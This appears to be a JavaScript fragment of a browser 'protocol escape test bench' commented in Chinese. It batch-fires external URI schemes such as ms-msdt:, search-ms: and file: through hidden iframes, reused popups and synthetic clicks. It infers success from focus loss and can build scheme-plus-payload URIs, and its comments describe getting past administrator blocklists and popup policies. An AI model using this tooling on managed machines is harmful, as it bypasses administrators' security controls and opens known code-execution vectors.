    if (method === "popup-reuse" || method === "tab-reuse") {
      // Single reusable auxiliary window/tab:
      // - Tool page NEVER navigates away and NEVER gets overwritten by "Blocked by administrator" pages!
      // - Reuses ONE window handle instead of opening 100 tabs; works smoothly in auto-loop!
      const isTab = method === "tab-reuse";
      const targetName = isTab ? "wb_proto_tab" : "wb_proto_runner";
      const feat = isTab ? "" : "popup=yes,width=460,height=260,left=20,top=20";
      let win = null;
      try {
        if (protoRunnerWin && !protoRunnerWin.closed) {
          win = protoRunnerWin;
        }
      } catch (_) {}
      let navigated = false;
      if (win) {
        try {
          win.location.href = uri;
          navigated = true;
        } catch (_) {}
      }
      if (!navigated) {
        try {
          win = window.open(uri, targetName, feat);
          if (win) protoRunnerWin = win;
        } catch (e) {
          info.error = String((e && e.message) || e);
        }
      }
      info.popup = win ? (isTab ? "tab-reused" : "popup-reused") : "blocked-or-handled";
      setTimeout(() => { try { window.focus(); } catch (_) {} }, 120);
      info.note = win
        ? (isTab ? "复用单标签触发（工具页永不被覆盖，已尝试切回焦点）" : "独立复用小窗触发（工具页永不被覆盖、自动连发不中断）")
        : "窗口被弹窗策略拦截，请允许当前站点弹窗一次后重试";
    } else if (method === "a-smart") {
      // Smart top-level trigger:
      // - Real OS external schemes (ms-settings:, steam:, wegame:, etc.) fire via top-level <a click>,
      //   which ACTUALLY pops Edge/Chrome's "Open <app>?" dialog WITHOUT opening a new tab or replacing the page!
      // - Page-navigating / URLBlocklist-prone schemes (file:, http:, https:, res:, mhtml:) automatically route
      //   into a hidden iframe so Edge's "blocked by administrator" error page NEVER wipes out Stage 0!
      if (isPageNav) {
        const frame = document.createElement("iframe");
        frame.style.cssText = "position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;opacity:0;border:0;pointer-events:none";
        frame.setAttribute("aria-hidden", "true");
        frame.src = uri;
        document.body.appendChild(frame);
        setTimeout(() => { try { frame.remove(); } catch (_) {} }, 3000);
        info.popup = "guarded-iframe";
        info.note = "高跳页风险协议（file/http/res/mhtml）已自动改走隐藏 iframe，防止拦截页覆盖工具页";
      } else {
        const a = document.createElement("a");
        a.href = uri;
        a.style.display = "none";
        document.body.appendChild(a);
        a.click();
        setTimeout(() => { try { a.remove(); } catch (_) {} }, 1000);
        info.popup = "top-anchor";
        info.note = "智能顶层直触（<a click>）：真实弹系统确认框、不弹空白新标签、不覆盖工具页";
      }
    } else if (method === "a-iframe" && !isPageNav) {
      protoSinkSeq += 1;
      const sinkName = "wb_proto_sink_" + protoSinkSeq;
      const frame = document.createElement("iframe");
      frame.name = sinkName;
      frame.style.cssText = "position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;opacity:0;border:0;pointer-events:none";
      frame.setAttribute("aria-hidden", "true");
      document.body.appendChild(frame);
      const a = document.createElement("a");
      a.href = uri;
      a.target = sinkName;
      a.style.display = "none";
      document.body.appendChild(a);
      a.click();
      setTimeout(() => {
        try { a.remove(); } catch (_) {}
        try { frame.remove(); } catch (_) {}
      }, 3500);
      info.popup = "hidden-iframe-target";
      info.note = "隐藏 iframe 承载（注意：新版 Edge/Chrome 会静默拦截 iframe 内的外部协议）";
    } else if (method === "iframe") {
      const frame = document.createElement("iframe");
      frame.style.cssText = "position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;opacity:0;border:0;pointer-events:none";
      frame.setAttribute("aria-hidden", "true");
      frame.src = uri;
      document.body.appendChild(frame);
      setTimeout(() => { try { frame.remove(); } catch (_) {} }, 3500);
      info.popup = "iframe";
      info.note = "隐藏 iframe.src 触发（仅适用于老旧 WebView，新版 Chromium 会拦截）";
    } else {
      let win = null;
      try { win = window.open(uri, "_blank"); } catch (e) { info.error = String((e && e.message) || e); }
      info.popup = win ? "opened" : "blocked-or-handled";
      if (win) {
        setTimeout(() => {
          try { if (win && !win.closed) win.close(); } catch (_) {}
          try { window.focus(); } catch (_) {}
        }, 650);
      }
      info.note = win
        ? "window.open 新标签（650ms 后自动关闭并尝试切回原页）"
        : "window.open 返回 null：被弹窗拦截，或浏览器直接交给了外部协议处理器";
    }
  } catch (e) {
    info.error = String((e && e.message) || e);
  }
  return info;
}

function miniDidTrigger(before, after) {
  return Boolean(
    after.pagehide ||
    after.hidden ||
    after.blurCount > before.blurCount ||
    after.inputBlurCount > before.inputBlurCount ||
    after.lostHasFocus
  );
}

function miniFocusVerdict(before, after, info) {
  if (after.pagehide || after.hidden) {
    return "✅ 页面被隐藏/卸载：浏览器已将该 URI 交给外部协议处理器";
  }
  if (after.blurCount > before.blurCount || after.inputBlurCount > before.inputBlurCount || after.lostHasFocus) {
    return "✅ 检测到失焦/焦点被抢占：已弹出「打开外部应用?」确认框或拉起外部应用";
  }
  if (info.popup === "opened") {
    return "仅创建了新标签页，页面未失焦：可能停在新标签内或未注册处理器";
  }
  return "未观察到焦点变化：可能被浏览器/策略拦截，或该协议未注册处理器";
}

async function miniProbeBackend(url) {
  const started = performance.now();
  const ctrl = typeof AbortController !== "undefined" ? new AbortController() : null;
  const timer = ctrl ? setTimeout(() => ctrl.abort(), 1500) : null;
  try {
    const res = await fetch(url, { method: "GET", mode: "cors", cache: "no-store", signal: ctrl ? ctrl.signal : undefined });
    return { url, ok: res.ok, status: res.status, ms: Math.round(performance.now() - started), error: "" };
  } catch (e) {
    const msg = e && e.name === "AbortError" ? "timeout" : (e && e.message) || "unreachable";
    return { url, ok: false, status: 0, ms: Math.round(performance.now() - started), error: msg };
  } finally {
    if (timer) clearTimeout(timer);
  }
}

async function runProtocolEnvReport() {
  const lines = [];
  lines.push(`[${miniStamp()}] 浏览器环境 / 离线能力自检（纯前端，不依赖后端）`);
  lines.push("");
  lines.push("--- 页面上下文 ---");
  lines.push(`href        : ${location.href}`);
  lines.push(`origin      : ${location.origin}`);
  lines.push(`protocol    : ${location.protocol}`);
  lines.push(`host        : ${location.host || "(空)"}`);
  let inIframe = false;
  try { inIframe = window.self !== window.top; } catch (_) { inIframe = true; }
  lines.push(`inIframe    : ${inIframe ? "是（跨源 iframe 可能拦截 local-network / 剪贴板）" : "否"}`);
  lines.push(`hasFocus    : ${typeof document.hasFocus === "function" ? document.hasFocus() : "unknown"}`);
  lines.push(`visibility  : ${document.visibilityState}`);
  lines.push(`online      : ${navigator.onLine}`);
  lines.push("");
  lines.push("--- 浏览器 ---");
  lines.push(`userAgent   : ${navigator.userAgent}`);
  lines.push(`platform    : ${navigator.platform || "(空)"}`);
  lines.push(`language    : ${navigator.language}`);
  lines.push(`screen      : ${screen.width}x${screen.height} @${window.devicePixelRatio || 1}x`);
  lines.push(`viewport    : ${window.innerWidth}x${window.innerHeight}`);
  lines.push("");
  lines.push("--- 前端能力 ---");
  lines.push(`clipboard.writeText : ${Boolean(navigator.clipboard && navigator.clipboard.writeText)}`);
  lines.push(`clipboard.readText  : ${Boolean(navigator.clipboard && navigator.clipboard.readText)}`);
  lines.push(`registerProtocolHandler : ${typeof navigator.registerProtocolHandler === "function"}`);
  lines.push(`localStorage        : ${(() => { try { localStorage.setItem("__wb_fe__", "1"); localStorage.removeItem("__wb_fe__"); return true; } catch (_) { return false; } })()}`);
  lines.push(`Blob/download       : ${typeof Blob === "function" && typeof URL.createObjectURL === "function"}`);
  lines.push("");
  lines.push("--- 后端连通性探测（1.5s 超时；失败可能是未启动或跨域被拦截） ---");
  const targets = [`${location.origin}/api/health`, "http://127.0.0.1:18999/api/health", "http://127.0.0.1:18998/api/keeper/status"];
  for (const url of targets) {
    const r = await miniProbeBackend(url);
    lines.push(`${r.ok ? "✅" : "❌"} ${url} -> ${r.ok ? `HTTP ${r.status}` : r.error || `HTTP ${r.status}`} (${r.ms}ms)`);
  }
  lines.push("");
  lines.push("结论：即使上面全部 ❌，本页所有协议触发动作仍可在浏览器内直接执行。");
  protoLog = lines.join("\n");
  protoLastVerdict = "自检完成";
  render();
}

async function runProtocolTrigger() {
  if (protoBusy) return;
  const uriEl = rootEl.querySelector("#wbm-proto-uri");
  if (uriEl) protoUri = uriEl.value;
  const waitEl = rootEl.querySelector("#wbm-proto-wait");
  if (waitEl && Number(waitEl.value)) protoWaitMs = Number(waitEl.value);
  const uri = miniNormalizeUri(protoUri);
  const method = protoMethod;
  const waitMs = Math.max(300, Math.min(15000, Number(protoWaitMs) || 2500));
  const lines = [];
  lines.push(`[${miniStamp()}] 纯前端协议触发尝试（不经过后端 ShellExecuteW）`);
  lines.push(`URI     : ${uri || "(空)"}`);
  lines.push(`方式    : ${method}   观察窗口: ${waitMs}ms`);
  if (!uri) {
    lines.push("❌ 未填写 URI");
    protoLog = lines.join("\n");
    protoLastVerdict = "URI 为空";
    render();
    return;
  }
  if (method === "same-tab") {
    lines.push("⚠️ same-tab 会直接跳转当前页面，若浏览器调起外部协议，工作台页面可能离开；结果已写入本地历史。");
  }
  protoBusy = true;
  protoLog = lines.join("\n");
  protoLastVerdict = "观察焦点中…";
  render();
  const watcher = miniFocusWatcher();
  const before = watcher.snapshot();
  const info = miniTriggerUri(uri, method);
  await miniSleep(waitMs);
  const after = watcher.snapshot();
  watcher.stop();
  lines.push("");
  lines.push(`触发返回: popup=${info.popup || "-"}${info.error ? " error=" + info.error : ""}`);
  if (info.note) lines.push(`说明    : ${info.note}`);
  lines.push(`焦点变化: blur ${before.blurCount} -> ${after.blurCount}；hidden=${after.hidden ? "是" : "否"}；pagehide=${after.pagehide ? "是" : "否"}；当前 hasFocus=${after.focused}`);
  const verdict = miniFocusVerdict(before, after, info);
  lines.push(`判断    : ${verdict}`);
  lines.push("");
  lines.push("提示：浏览器侧触发与后端 ShellExecuteW 的差异在于浏览器会先弹「打开 xx?」确认，且受弹窗/协议策略限制。");
  protoLog = lines.join("\n");
  protoLastVerdict = (after.pagehide || after.hidden)
    ? "疑似已调起（页面隐藏）"
    : after.blurCount > before.blurCount
    ? "疑似弹框/调起（失焦）"
    : info.popup === "opened"
    ? "仅新标签页"
    : "无反应";
  protoBusy = false;
  render();
}

function buildBatchLog() {
  const b = protoBatch;
  const lines = [];
  lines.push(b.header);
  lines.push(
    protoAutoRunning
      ? "模式：⚡ 自动连发中（当前页不切标签，按「停止」可随时中断）"
      : "模式：当前页直触（禁用协议不弹空白页；可自动连发，也可按 Space/Enter 逐条手势步进）"
  );
  lines.push("");
  for (let i = 0; i < b.list.length; i += 1) {
    const r = b.results[i];
    const uri = b.list[i];
    if (r) {
      lines.push(`[${i + 1}/${b.list.length}] ${String(r.tag).padEnd(20, " ")} ${uri}${r.detail ? "  " + r.detail : ""}`);
    } else if (b.armed && i === b.idx) {
      lines.push(`[${i + 1}/${b.list.length}] ▶ 下一条待触发           ${uri}`);
    } else {
      lines.push(`[${i + 1}/${b.list.length}] ⏳ 等待中                 ${uri}`);
    }
  }
  if (b.results.length > 0 && (!b.armed || b.results.length >= b.list.length || !protoAutoRunning)) {
    const triggered = b.results.filter((r) => r && (r.tag.includes("调起") || r.tag.includes("失焦"))).length;
    lines.push("");
    lines.push(`--- 汇总: 已测 ${b.results.length}/${b.list.length}，疑似可触发 ${triggered} ---`);
    lines.push("注：结果基于页面失焦/可见性变化推断；若某协议弹出系统确认框请观察并记录。");
  }
  return lines.join("\n");
}

async function runSingleMatrixTrigger(uri) {
  if (protoBusy) return;
  const clean = miniNormalizeUri(uri);
  if (!clean) return;
  const waitMs = Math.max(300, Math.min(8000, Number(protoIntervalMs) || 700));
  protoBusy = true;
  protoLastVerdict = `触发: ${clean}`;
  render();
  const watcher = miniFocusWatcher();
  const before = watcher.snapshot();
  const info = miniTriggerUri(clean, protoMethod);
  await miniSleep(waitMs);
  const after = watcher.snapshot();
  watcher.stop();
  const blurDelta = (after.blurCount - before.blurCount) + (after.inputBlurCount - before.inputBlurCount);
  const hit = miniDidTrigger(before, after);
  const tag = (after.pagehide || after.hidden)
    ? "疑似调起(隐藏)"
    : hit
    ? "疑似弹框/调起(失焦)"
    : info.error
    ? "异常:" + info.error
    : "无反应";
  protoMatrixResults[clean] = { tag, blurDelta, hit };
  const line = `[${miniStamp()}] ${hit ? "✅" : "·"} ${tag.padEnd(18, " ")} ${clean}  (method=${protoMethod} blur+${blurDelta})`;
  protoLog = protoLog ? protoLog + "\n" + line : line;
  protoLastVerdict = `${clean} -> ${tag}`;
  protoBusy = false;
  render();
}

async function runAutoProtocolBatch() {
  if (protoBusy || protoAutoRunning) return;
  const listEl = rootEl.querySelector("#wbm-proto-schemes");
  if (listEl) protoSchemesText = listEl.value;
  const intervalEl = rootEl.querySelector("#wbm-proto-interval");
  if (intervalEl && Number(intervalEl.value)) protoIntervalMs = Number(intervalEl.value);
  const list = miniParseSchemeList(protoSchemesText).map(miniNormalizeUri).filter(Boolean);
  if (!list.length) {
    toast("❌ 协议列表为空");
    return;
  }
  const intervalMs = Math.max(250, Math.min(10000, Number(protoIntervalMs) || 700));
  const method = protoMethod;
  // Synchronously pre-open ONE reusable runner window inside the click gesture so
  // subsequent async iterations never hit popup blockers and NEVER overwrite the tool page!
  if (method === "popup-reuse" || method === "tab-reuse") {
    ensureProtoRunnerWin(method === "tab-reuse");
  }
  protoBatch = {
    list,
    idx: 0,
    results: [],
    armed: true,
    header: `[${miniStamp()}] ⚡ 纯前端协议自动连发（共 ${list.length} 项，方式 ${method}，间隔 ${intervalMs}ms）`
  };
  protoAutoRunning = true;
  protoAutoAbort = false;
  protoBusy = true;
  protoLog = buildBatchLog();
  protoLastVerdict = `自动连发 0/${list.length}`;
  render();

  for (let i = 0; i < list.length; i += 1) {
    if (protoAutoAbort || isMiniInactive()) break;
    protoBatch.idx = i;
    const uri = list[i];
    const watcher = miniFocusWatcher();
    const before = watcher.snapshot();
    const info = miniTriggerUri(uri, method);
    await miniSleep(intervalMs);
    const after = watcher.snapshot();
    watcher.stop();
    const blurDelta = (after.blurCount - before.blurCount) + (after.inputBlurCount - before.inputBlurCount);
    const hit = miniDidTrigger(before, after);
    let tag = "无反应";
    if (after.pagehide || after.hidden) tag = "页面隐藏/卸载(疑似已调起)";
    else if (hit) tag = "失焦(疑似弹框/调起)";
    else if (info.error) tag = "异常:" + info.error;
    const detail = `(method=${method} blur+${blurDelta})`;
    protoBatch.results[i] = { uri, tag, detail };
    protoMatrixResults[uri] = { tag, blurDelta, hit };
    protoBatch.idx = i + 1;
    protoLog = buildBatchLog();
    protoLastVerdict = `自动连发 ${i + 1}/${list.length}`;
    const logEl = rootEl.querySelector("#wbm-proto-log");
    if (logEl) {
      logEl.textContent = protoLog;
      logEl.scrollTop = logEl.scrollHeight;
    } else {
      render();
    }
  }

  protoAutoRunning = false;
  protoBusy = false;
  if (method === "popup-reuse" || method === "tab-reuse") {
    closeProtoRunnerWin();
  }
  protoBatch.armed = protoBatch.idx < list.length;
  protoLog = buildBatchLog();
  const hits = protoBatch.results.filter((r) => r && (r.tag.includes("调起") || r.tag.includes("失焦"))).length;
  protoLastVerdict = protoAutoAbort
    ? `已中止 (${protoBatch.results.length}/${list.length} · 命中 ${hits})`
    : `自动连发完成 (${protoBatch.results.length}/${list.length} · 命中 ${hits})`;
  render();
}

function stopAutoProtocolBatch() {
  protoAutoAbort = true;
  closeProtoRunnerWin();
}

function startProtocolBatch() {
  if (protoBusy) return;
  const listEl = rootEl.querySelector("#wbm-proto-schemes");
  if (listEl) protoSchemesText = listEl.value;
  const intervalEl = rootEl.querySelector("#wbm-proto-interval");
  if (intervalEl && Number(intervalEl.value)) protoIntervalMs = Number(intervalEl.value);
  const list = miniParseSchemeList(protoSchemesText).map(miniNormalizeUri).filter(Boolean);
  if (!list.length) {
    protoLog = `[${miniStamp()}] 纯前端协议批量试探\n❌ 列表为空`;
    protoLastVerdict = "列表为空";
    toast("❌ 协议列表为空");
    render();
    return;
  }
  const intervalMs = Math.max(300, Math.min(10000, Number(protoIntervalMs) || 1500));
  protoBatch = {
    list,
    idx: 0,
    results: [],
    armed: true,
    header: `[${miniStamp()}] 纯前端协议批量试探（共 ${list.length} 项，方式 ${protoMethod}，每项观察 ${intervalMs}ms）`
  };
  protoLog = buildBatchLog();
  protoLastVerdict = `批量 0/${list.length}`;
  render();
}

async function stepProtocolBatch() {
  if (protoBusy || !protoBatch.armed) return;
  if (protoBatch.idx >= protoBatch.list.length) return;
  const listEl = rootEl.querySelector("#wbm-proto-schemes");
  if (listEl) protoSchemesText = listEl.value;
  const intervalEl = rootEl.querySelector("#wbm-proto-interval");
  if (intervalEl && Number(intervalEl.value)) protoIntervalMs = Number(intervalEl.value);
  const intervalMs = Math.max(300, Math.min(10000, Number(protoIntervalMs) || 1500));
  const method = protoMethod;
  const i = protoBatch.idx;
  const uri = protoBatch.list[i];
  protoBusy = true;
  protoLastVerdict = `触发中 ${i + 1}/${protoBatch.list.length}`;
  render();
  const watcher = miniFocusWatcher();
  const before = watcher.snapshot();
  const info = miniTriggerUri(uri, method); // synchronous inside the click handler -> keeps user gesture
  await miniSleep(intervalMs);
  const after = watcher.snapshot();
  watcher.stop();
  const blurDelta = (after.blurCount - before.blurCount) + (after.inputBlurCount - before.inputBlurCount);
  const hit = miniDidTrigger(before, after);
  let tag = "无反应";
  if (after.pagehide || after.hidden) tag = "页面隐藏/卸载(疑似已调起)";
  else if (hit) tag = "失焦(疑似弹框/调起)";
  else if (info.popup === "opened") tag = "仅新标签页";
  else if (info.error) tag = "异常:" + info.error;
  const detail = `(method=${method} blur+${blurDelta})`;
  protoBatch.results[i] = { uri, tag, detail };
  protoMatrixResults[uri] = { tag, blurDelta, hit };
  protoBatch.idx = i + 1;
  protoBusy = false;
  protoLog = buildBatchLog();
  protoLastVerdict = `批量 ${protoBatch.idx}/${protoBatch.list.length}`;
  render();
}

function skipProtocolBatch() {
  if (protoBusy || !protoBatch.armed) return;
  if (protoBatch.idx >= protoBatch.list.length) return;
  const i = protoBatch.idx;
  protoBatch.results[i] = { uri: protoBatch.list[i], tag: "已跳过", detail: "" };
  protoBatch.idx = i + 1;
  protoLog = buildBatchLog();
  protoLastVerdict = `批量 ${protoBatch.idx}/${protoBatch.list.length}`;
  render();
}

function endProtocolBatch() {
  if (protoBusy) return;
  protoBatch.armed = false;
  protoBatch.idx = protoBatch.list.length;
  protoLog = buildBatchLog();
  protoLastVerdict = "批量已结束";
  render();
}

async function runProtocolCompose() {
  const schemeEl = rootEl.querySelector("#wbm-proto-cscheme");
  if (schemeEl) protoComposeScheme = schemeEl.value;
  const payloadEl = rootEl.querySelector("#wbm-proto-cpayload");
  if (payloadEl) protoComposePayload = payloadEl.value;
  let base = String(protoComposeScheme || "").trim();
  if (base && !base.endsWith(":") && !base.includes("://")) base += ":";
  const payload = String(protoComposePayload || "");
  const body = protoComposeEncode ? encodeURIComponent(payload) : payload;
  const uri = base + body;
  const lines = [];
  lines.push(`[${miniStamp()}] URI 组装`);
  lines.push(`scheme  : ${protoComposeScheme || "(空)"}`);
  lines.push(`payload : ${payload || "(空)"}${protoComposeEncode ? "（已 URL 编码）" : "（原样拼接）"}`);
  lines.push(`URI     : ${uri}`);
  if (protoComposeCopy) {
    const ok = await copySafe(uri);
    lines.push(`复制到剪贴板: ${ok ? "✅ 成功" : "❌ 失败（需手动选中复制）"}`);
  }
  if (protoComposeOpen && uri) {
    const watcher = miniFocusWatcher();
    const before = watcher.snapshot();
    const info = miniTriggerUri(uri, protoMethod);
    protoBusy = true;
    protoLog = lines.join("\n");
    render();
    await miniSleep(Math.max(500, Math.min(10000, Number(protoWaitMs) || 2000)));
    const after = watcher.snapshot();
    watcher.stop();
    protoBusy = false;
    lines.push(`window.open 触发: popup=${info.popup || "-"}${info.error ? " error=" + info.error : ""}`);
    lines.push(`焦点变化: blur ${before.blurCount} -> ${after.blurCount}；hidden=${after.hidden ? "是" : "否"}`);
    lines.push(`判断    : ${miniFocusVerdict(before, after, info)}`);
  }
  protoLog = lines.join("\n");
  protoLastVerdict = uri ? "已组装" : "URI 为空";
  render();
}

async function runProtocolClipboard() {
  const text = String(protoUri || "");
  const lines = [];
  lines.push(`[${miniStamp()}] 纯前端剪贴板测试`);
  lines.push(`待写入长度: ${text.length} 字符`);
  const ok = await copySafe(text);
  lines.push(`写入剪贴板: ${ok ? "✅ 成功" : "❌ 失败（浏览器未授权或被 iframe 策略拦截）"}`);
  if (ok && navigator.clipboard && typeof navigator.clipboard.readText === "function") {
    try {
      const back = await navigator.clipboard.readText();
      lines.push(`回读校验  : ${back === text ? "✅ 一致" : "⚠️ 不一致（可能读取到旧内容或被拒绝）"}，回读长度 ${back.length}`);
    } catch (e) {
      lines.push(`回读校验  : ⚠️ 读取被拒绝（${(e && e.message) || e}），写入本身已成功`);
    }
  }
  lines.push("");
  lines.push("--- 写入内容 ---");
  lines.push(text);
  protoLog = lines.join("\n");
  protoLastVerdict = ok ? "剪贴板写入成功" : "剪贴板写入失败";
  render();
}

function runProtocolDownload() {
  const filename = `wb-protocol-lab-${new Date().toISOString().replace(/[:.]/g, "-").slice(0, 19)}.txt`;
  const content = protoLog || "";
  const lines = [];
  lines.push(`[${miniStamp()}] 导出前端测试记录`);
  lines.push(`文件名: ${filename}  大小: ${new Blob([content]).size} 字节`);
  try {
    const blob = new Blob([content], { type: "text/plain;charset=utf-8" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = filename;
    a.style.display = "none";
    document.body.appendChild(a);
    a.click();
    setTimeout(() => { try { a.remove(); URL.revokeObjectURL(url); } catch (_) {} }, 2000);
    lines.push("✅ 已触发浏览器下载（纯前端 Blob，不经过后端）");
  } catch (e) {
    lines.push(`❌ 下载失败: ${(e && e.message) || e}`);
  }
  protoLog = lines.join("\n");
  protoLastVerdict = "已导出";
  render();
}

function renderProtocolTab() {
  const b = protoBatch;
  const bTotal = b.list.length;
  const bDone = b.armed && b.results.length >= bTotal;
  const bActive = b.armed && !bDone;
  const bNextUri = bActive ? String(b.list[b.idx] || "") : "";
  const bNextShort = bNextUri.length > 30 ? bNextUri.slice(0, 30) + "…" : bNextUri;
  const parsedList = miniParseSchemeList(protoSchemesText).map(miniNormalizeUri).filter(Boolean);
  return `
    <div class="wbm-card" style="border-color:#bfdbfe;background:linear-gradient(180deg,#ffffff 0%,#f8fbff 100%)">
      <div class="wbm-card-head" style="margin-bottom:6px">
        <div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap">
          <h3>🧪 纯前端协议逃逸实测台（零后端 · 当前页直触不切标签）</h3>
          <span class="wbm-pill ${protoBusy ? "warn" : "ok"}">${protoAutoRunning ? "自动连发中…" : protoBusy ? "观察中…" : "就绪"}</span>
          ${protoLastVerdict ? `<span class="wbm-pill gray">${esc(protoLastVerdict)}</span>` : ""}
        </div>
        <div style="display:flex;gap:6px;flex-wrap:wrap">
          <button type="button" class="wbm-btn xs" id="wbm-proto-env">🧩 环境自检</button>
          <button type="button" class="wbm-btn xs" id="wbm-proto-clip">📋 剪贴板测试</button>
          <button type="button" class="wbm-btn xs" id="wbm-proto-download">💾 导出记录</button>
          <button type="button" class="wbm-btn xs" id="wbm-proto-clear">🗑 清空输出</button>
        </div>
      </div>
      <div style="font-size:12.5px;color:var(--m-sub)">
        默认采用 <code>popup-reuse</code>（独立复用小窗）：点击瞬间预开 <b>1 个小窗</b>承载所有协议，哪怕严格环境把任意协议都替换成「已禁止」页，也只会落在小窗内——<b>工具页始终保持不被覆盖、自动连发绝不中断</b>，跑完自动关闭小窗。
      </div>
    </div>

    <div class="wbm-grid2">
      <div class="wbm-card">
        <div class="wbm-card-head"><h3>🔫 单条协议触发 & 全局触发方式</h3></div>
        <label style="font-size:12px;color:var(--m-sub)">要触发的 URI（任意协议，如 ms-settings: / ms-msdt: / search-ms: / vscode:）</label>
        <input type="text" id="wbm-proto-uri" class="wbm-input" style="margin:4px 0 8px" value="${esc(protoUri)}" placeholder="ms-settings:" spellcheck="false" />
        <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:flex-end">
          <div style="flex:1;min-width:170px">
            <label style="font-size:12px;color:var(--m-sub)">触发方式（同时作用于批量与矩阵墙）</label>
            <select id="wbm-proto-method" class="wbm-input" style="margin-top:4px">
              <option value="popup-reuse" ${protoMethod === "popup-reuse" ? "selected" : ""}>🪟 独立复用小窗（推荐 · 工具页永不被覆盖、自动连发不中断）</option>
              <option value="tab-reuse" ${protoMethod === "tab-reuse" ? "selected" : ""}>📑 复用单标签页（不覆盖工具页 · 仅占用 1 个辅助标签）</option>
              <option value="a-smart" ${protoMethod === "a-smart" ? "selected" : ""}>🎯 智能顶层直触（仅拦截 file:// 的环境可用）</option>
              <option value="iframe" ${protoMethod === "iframe" ? "selected" : ""}>📦 隐藏 iframe.src（仅老旧 WebView 有效）</option>
            </select>
          </div>
          <div style="width:115px">
            <label style="font-size:12px;color:var(--m-sub)">单条观察 (ms)</label>
            <input type="number" id="wbm-proto-wait" class="wbm-input" style="margin-top:4px" min="300" max="15000" step="100" value="${esc(protoWaitMs)}" />
          </div>
        </div>
        <div style="margin-top:10px">
          <button type="button" class="wbm-btn primary" id="wbm-proto-fire" ${protoBusy ? "disabled" : ""}>🚀 浏览器触发</button>
        </div>
      </div>

      <div class="wbm-card">
        <div class="wbm-card-head">
          <h3>🔁 批量协议探测（共 ${parsedList.length} 条）</h3>
        </div>
        <div style="display:flex;gap:5px;flex-wrap:wrap;margin-bottom:6px">
          ${Object.keys(PROTO_PRESETS)
            .map((k) => `<button type="button" class="wbm-btn xs" data-proto-preset="${esc(k)}">${esc(PROTO_PRESETS[k].label)} (${PROTO_PRESETS[k].items.length})</button>`)
            .join("")}
          <button type="button" class="wbm-btn xs" data-proto-preset="all">🔥 全部载入 (${getPresetSchemes("all").length})</button>
        </div>
        <label style="font-size:12px;color:var(--m-sub)">协议列表（每行一个，可用 # 注释，点上方预设一键载入）</label>
        <textarea id="wbm-proto-schemes" class="wbm-textarea" style="min-height:130px;margin:4px 0 8px" spellcheck="false">${esc(protoSchemesText)}</textarea>
        <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:flex-end">
          <div style="width:115px">
            <label style="font-size:12px;color:var(--m-sub)">每条间隔 (ms)</label>
            <input type="number" id="wbm-proto-interval" class="wbm-input" style="margin-top:4px" min="250" max="10000" step="100" value="${esc(protoIntervalMs)}" />
          </div>
          <div style="flex:1;display:flex;align-items:flex-end;gap:6px;flex-wrap:wrap">
            ${
              protoAutoRunning
                ? `<button type="button" class="wbm-btn danger" id="wbm-proto-auto-stop">⏹ 停止自动连发 (${b.results.length}/${bTotal})</button>`
                : `<button type="button" class="wbm-btn primary" id="wbm-proto-auto" ${protoBusy ? "disabled" : ""}>⚡ 一键自动连发全部</button>`
            }
            ${
              !protoAutoRunning && !b.armed
                ? `<button type="button" class="wbm-btn xs" id="wbm-proto-batch" ${protoBusy ? "disabled" : ""}>▶ 逐条手势步进</button>`
                : !protoAutoRunning && bActive
                ? `<button type="button" class="wbm-btn primary" id="wbm-proto-batch-step" ${protoBusy ? "disabled" : ""}>🚀 下一条 (${b.idx + 1}/${bTotal}): ${esc(bNextShort)}</button>
                   <button type="button" class="wbm-btn xs" id="wbm-proto-batch-skip" ${protoBusy ? "disabled" : ""}>⏭ 跳过</button>
                   <button type="button" class="wbm-btn xs" id="wbm-proto-batch-end" ${protoBusy ? "disabled" : ""}>⏹ 结束</button>`
                : !protoAutoRunning && bDone
                ? `<span class="wbm-pill ok">✅ 完成 ${b.results.length}/${bTotal}</span>
                   <button type="button" class="wbm-btn xs" id="wbm-proto-batch-reset">🔄 重置</button>`
                : ""
            }
          </div>
        </div>
        <div style="font-size:11.5px;color:var(--m-muted);margin-top:6px">
          💡 <b>自动连发</b>适合快速批量扫一遍（不切标签）；若目标浏览器内核要求每次外部协议都必须有独立手势，可切「逐条手势步进」或直接点下方矩阵墙（步进状态下可按 <code>Space</code>/<code>Enter</code> 连按触发）。
        </div>
      </div>
    </div>

    <div class="wbm-card">
      <div class="wbm-card-head">
        <h3>🧱 协议矩阵墙（单点即触 · 留在本页 · 绿色=失焦/疑似可调起）</h3>
        <span class="wbm-pill gray">已测 ${Object.keys(protoMatrixResults).length} · 命中 ${Object.values(protoMatrixResults).filter((x) => x && x.hit).length}</span>
      </div>
      <div style="display:flex;flex-wrap:wrap;gap:6px;max-height:170px;overflow:auto;padding:2px 0">
        ${parsedList
          .map((u) => {
            const st = protoMatrixResults[u];
            const style = st
              ? st.hit
                ? "border-color:#16a34a;background:#dcfce7;color:#166534;font-weight:700"
                : "border-color:#cbd5e1;background:#f1f5f9;color:#64748b"
              : "";
            const prefix = st ? (st.hit ? "✅ " : "· ") : "";
            return `<button type="button" class="wbm-btn xs" style="${style}" data-proto-chip="${esc(u)}" ${protoBusy ? "disabled" : ""} title="${esc(st ? st.tag : "点击在当前页直接触发")}">${prefix}${esc(u)}</button>`;
          })
          .join("")}
      </div>
    </div>

    <div class="wbm-card">
      <div class="wbm-card-head"><h3>🧷 URI 组装 + 复制 / 触发</h3></div>
      <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:flex-end">
        <div style="width:170px">
          <label style="font-size:12px;color:var(--m-sub)">协议前缀</label>
          <input type="text" id="wbm-proto-cscheme" class="wbm-input" style="margin-top:4px" value="${esc(protoComposeScheme)}" placeholder="ms-msdt:" spellcheck="false" />
        </div>
        <div style="flex:1;min-width:200px">
          <label style="font-size:12px;color:var(--m-sub)">协议负载</label>
          <input type="text" id="wbm-proto-cpayload" class="wbm-input" style="margin-top:4px" value="${esc(protoComposePayload)}" placeholder="原样或编码后拼在 scheme 后面" spellcheck="false" />
        </div>
      </div>
      <div style="display:flex;gap:12px;flex-wrap:wrap;margin-top:10px;font-size:12.5px">
        <label><input type="checkbox" id="wbm-proto-cencode" ${protoComposeEncode ? "checked" : ""} /> URL 编码负载</label>
